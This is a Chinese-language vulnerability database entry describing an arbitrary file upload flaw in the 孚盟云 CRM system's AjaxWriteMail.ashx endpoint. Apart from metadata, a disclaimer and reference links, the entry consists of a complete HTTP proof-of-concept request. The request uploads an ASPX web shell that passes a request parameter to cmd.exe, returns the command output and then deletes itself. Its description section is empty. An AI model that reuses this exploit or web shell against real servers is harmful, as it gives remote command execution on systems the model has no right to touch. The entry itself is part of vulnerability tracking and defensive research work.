---
title: 孚盟云CRM管理系统 /AjaxWriteMail.ashx 路径存在任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 孚盟云
product: 孚盟云
published: '2024-04-23'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/ad2802b0-56f4-402e-bfa0-e6c6aa1b0185
biupoc_url: https://poc.biu.life/ti/a4hHhjI98smVOXbu70-vvAhs1RkkYHcKun8yr6Bj7VPghjLq4cZ1IsS37eg6f-WtrXWuIct2bIbROes5CJRPF3VizN8lIo48DtHOkBBLeHvOf5BmOSIjVeohVSmpbq1LQhXJM3Vqd1ffjXG8
references:
- https://ddpoc.com/DVB-2025-10245.html
- https://mrxn.net/jswz/fumacrm-AjaxWriteMail-SQLi.html
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxWriteMail-sqli.html
- https://www.gm7.org/archives/37539
- https://security.zone.ci/secarticles/wx/492670.html
---

# 孚盟云CRM管理系统 /AjaxWriteMail.ashx 路径存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/a4hHhjI98smVOXbu70-vvAhs1RkkYHcKun8yr6Bj7VPghjLq4cZ1IsS37eg6f-WtrXWuIct2bIbROes5CJRPF3VizN8lIo48DtHOkBBLeHvOf5BmOSIjVeohVSmpbq1LQhXJM3Vqd1ffjXG8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：孚盟云
- **收录日期**：2024-04-23
- **PoC 状态**：Public

## 描述

/

## PoC

```http
POST /m/Dingding/Ajax/AjaxWriteMail.ashx?method=UpLoadAttachment HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryKNt0t4vBe8cX9rZk

------WebKitFormBoundaryKNt0t4vBe8cX9rZk
Content-Disposition: form-data; name="file"; filename="test.aspx"
Content-Type: text/plain

<%@ Page Language="Jscript" validateRequest="false" %>
<%
var c=new System.Diagnostics.ProcessStartInfo("cmd");
var e=new System.Diagnostics.Process();
var out:System.IO.StreamReader,EI:System.IO.StreamReader;
c.UseShellExecute=false;
c.RedirectStandardOutput=true;
c.RedirectStandardError=true;
e.StartInfo=c;
c.Arguments="/c " + Request.Item["cmd"];
e.Start();
out=e.StandardOutput;
EI=e.StandardError;
e.Close();
Response.Write(out.ReadToEnd() + EI.ReadToEnd());
System.IO.File.Delete(Request.PhysicalPath);
Response.End();%>
------WebKitFormBoundaryKNt0t4vBe8cX9rZk--
```

独立文件：[`pocs/2024/2024_孚盟云crm管理系统-ajaxwritemail-ashx-路径存在任意文件上传漏洞.http`](../../pocs/2024/2024_孚盟云crm管理系统-ajaxwritemail-ashx-路径存在任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/ad2802b0-56f4-402e-bfa0-e6c6aa1b0185
- https://ddpoc.com/DVB-2025-10245.html
- https://mrxn.net/jswz/fumacrm-AjaxWriteMail-SQLi.html
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxWriteMail-sqli.html
- https://www.gm7.org/archives/37539
- https://security.zone.ci/secarticles/wx/492670.html
